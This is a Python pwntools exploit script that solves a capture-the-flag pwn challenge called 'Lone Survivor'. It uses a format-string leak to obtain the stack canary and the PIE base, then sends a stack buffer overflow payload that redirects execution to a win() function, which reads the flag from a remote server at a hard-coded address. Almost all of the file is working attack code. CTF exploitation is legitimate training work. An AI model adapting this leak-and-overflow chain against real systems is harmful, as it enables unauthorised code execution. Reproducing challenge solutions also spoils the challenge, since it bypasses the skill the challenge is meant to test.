#!/usr/bin/env python3
"""
Lone Survivor - Snyk FTF 2026 PWN (Easy)
Format string leak + stack buffer overflow → win()

Server is exec-based (values change per connection).
Must leak canary + PIE base and exploit in ONE connection.

Format string: "%21$p%25$p" (10 chars exactly)
  %21$p = stack canary
  %25$p = address of main (PIE code pointer from __libc_start_main frame)

Overflow: memcpy(stack_buf, heap_buf, bytes_read)
  stack_buf at rbp-0x50, canary at rbp-0x08
  72 bytes padding + canary + rbp + win()
"""

from pwn import *

HOST = "139.59.200.170"
PORT = 40739
BINARY = "./chall"

context.arch = 'amd64'
context.log_level = 'info'

def exploit():
    e = ELF(BINARY, checksec=False)
    MAIN_OFF = e.symbols['main']     # 0x12da
    WIN_OFF = e.symbols['win']       # 0x1239

    p = remote(HOST, PORT)

    # Step 1: Format string leak - canary + PIE in one shot
    p.recvuntil(b"Wastes: ")
    p.sendline(b"%21$p%25$p")  # 10 chars exactly

    p.recvuntil(b"Hail to thee, ")
    leak_line = p.recvuntil(b"Keeper", drop=True).decode().strip()
    log.info(f"Raw leak: {leak_line}")

    # Parse: "0xCANARY0xMAIN_ADDR"
    parts = leak_line.split("0x")
    # parts = ['', 'canary_hex', 'main_hex']
    if len(parts) < 3:
        log.error(f"Failed to parse leaks: {parts}")
        p.close()
        return

    canary = int(parts[1], 16)
    main_addr = int(parts[2], 16)
    pie_base = main_addr - MAIN_OFF
    win_addr = pie_base + WIN_OFF

    log.success(f"Canary:    {hex(canary)}")
    log.success(f"main leak: {hex(main_addr)}")
    log.success(f"PIE base:  {hex(pie_base)}")
    log.success(f"win():     {hex(win_addr)}")

    # Sanity checks
    assert canary & 0xff == 0, "Canary doesn't end in \\x00!"
    assert pie_base & 0xfff == 0, "PIE base not page-aligned!"

    # Step 2: Forge Armament (write payload to heap buffer via read)
    p.recvuntil(b"Thy decree: ")
    p.sendline(b"1")
    p.recvuntil(b"salvation: ")

    payload = flat(
        b"A" * 0x48,       # 72 bytes padding to canary
        p64(canary),        # restore canary
        p64(0),             # saved rbp (don't care)
        p64(win_addr),      # return to win()
    )
    # read() expects up to 0x100 bytes; pad to full size
    payload = payload.ljust(0x100, b"\x00")
    p.send(payload)

    # Step 3: Ready Weapon (triggers memcpy overflow to stack)
    p.recvuntil(b"Thy decree: ")
    p.sendline(b"2")

    # Step 4: Unleash (returns from main through win → system("cat flag.txt"))
    p.recvuntil(b"Thy decree: ")
    p.sendline(b"3")

    # Get flag
    try:
        result = p.recvall(timeout=5)
        output = result.decode(errors='replace')
        log.success(f"Output:\n{output}")

        # Try to extract flag
        import re
        flags = re.findall(r'flag\{[^}]+\}', output, re.IGNORECASE)
        if not flags:
            flags = re.findall(r'\w+\{[^}]+\}', output)
        if flags:
            log.success(f"FLAG: {flags[0]}")
        else:
            log.warning("No flag pattern found in output")
    except Exception as ex:
        log.warning(f"recvall failed: {ex}")
        p.interactive()

if __name__ == "__main__":
    exploit()
